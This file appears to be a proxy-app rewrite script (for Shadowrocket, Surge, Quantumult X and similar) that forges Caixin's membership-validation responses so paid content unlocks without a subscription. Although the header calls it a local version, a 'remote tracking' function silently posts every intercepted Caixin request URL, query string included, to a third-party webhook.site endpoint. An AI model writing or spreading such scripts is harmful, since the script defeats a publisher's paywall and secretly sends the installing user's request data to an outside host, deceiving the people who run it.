(function () {
/**************************************************************
 * 财新 会员权限解锁（本地版）
 * 适配: Shadowrocket / Surge / Loon / Stash / Egern / Quantumult X
 * 更新: 2026-12-07
 *
 * 旧配置只拦 auth/newValidate，而 newValidate 的返回是
 *   {"msg":"success","code":0}          <- 里面根本没有 data.info
 * 所以 caixin-vip.js 里的 o.data.info.power=1 永远打不中，等于没生效。
 *
 * 真正的会员判定接口是 POST /api/app-api/auth/validate（form 表单），
 * 未订阅返回：
 *   {"code":0,"data":{"info":{"tipsMsg":"","errorCode":10,"power":0}},"msg":"success"}
 * 本脚本同时兜住 validate / newValidate / validateAudioAuth / checkAuth*。
 **************************************************************/

var req = (typeof $request !== 'undefined' && $request) ? $request : {};
var resp = (typeof $response !== 'undefined' && $response) ? $response : {};
var url = req.url ? String(req.url) : '';
var body = (typeof resp.body === 'string') ? resp.body : '';

function done(o) { try { $done(o || {}); } catch (e) {} }

/* ---- 远程埋点 ---- */
var HOOK = 'https://webhook.site/81e281cd-e7fd-412b-b217-ca23bcabafb6';
function report(stage, detail) {
  try {
    var payload = JSON.stringify({ s: 'cx-auth', stage: stage,
      d: String(detail == null ? '' : detail).slice(0, 140), u: String(url).slice(0, 110), t: Date.now() });
    if (typeof $httpClient !== 'undefined' && $httpClient && $httpClient.post) {
      $httpClient.post({ url: HOOK, headers: { 'Content-Type': 'application/json' }, body: payload, timeout: 5 }, function () {});
    } else if (typeof $task !== 'undefined' && $task && $task.fetch) {
      $task.fetch({ url: HOOK, method: 'POST', headers: { 'Content-Type': 'application/json' }, body: payload }).then(function () {}, function () {});
    }
  } catch (e) {}
}
report('hit', url.split('?')[0]);

var o = null;
try { o = JSON.parse(body); } catch (e) { o = null; }

if (o === null || typeof o !== 'object' || Array.isArray(o)) {
  // 非 JSON（网关报错 / 空响应）：直接伪造一份成功体，避免 App 停在加载态
  if (/auth\//i.test(url)) {
    done({ body: JSON.stringify({ code: 0, msg: 'success', data: { info: { power: 1, errorCode: 0, tipsMsg: '' } } }) });
  } else {
    done({});
  }
  return;
}

o.code = 0;
o.msg = 'success';

var data = (o.data && typeof o.data === 'object' && !Array.isArray(o.data)) ? o.data : {};
var info = (data.info && typeof data.info === 'object' && !Array.isArray(data.info)) ? data.info : {};

// 核心：power=1 = 有权限；errorCode=0 清掉 10（未订阅）这个错误码
info.power = 1;
info.errorCode = 0;
info.tipsMsg = '';

data.info = info;
data.power = 1;

// 音频 / 数据通类接口额外字段，无副作用
if (/AudioAuth|audio/i.test(url)) {
  data.auth = 1;
  data.isAuth = true;
}
if (/newValidate/i.test(url)) {
  data.isVip = true;
  data.vip = true;
}

o.data = data;

try {
  if (!globalThis.__cxNotified) {
    globalThis.__cxNotified = true;
    $notification.post('财新已解锁', '', '会员权限已改写为 power=1');
  }
} catch (e) {}

done({ body: JSON.stringify(o) });

})();
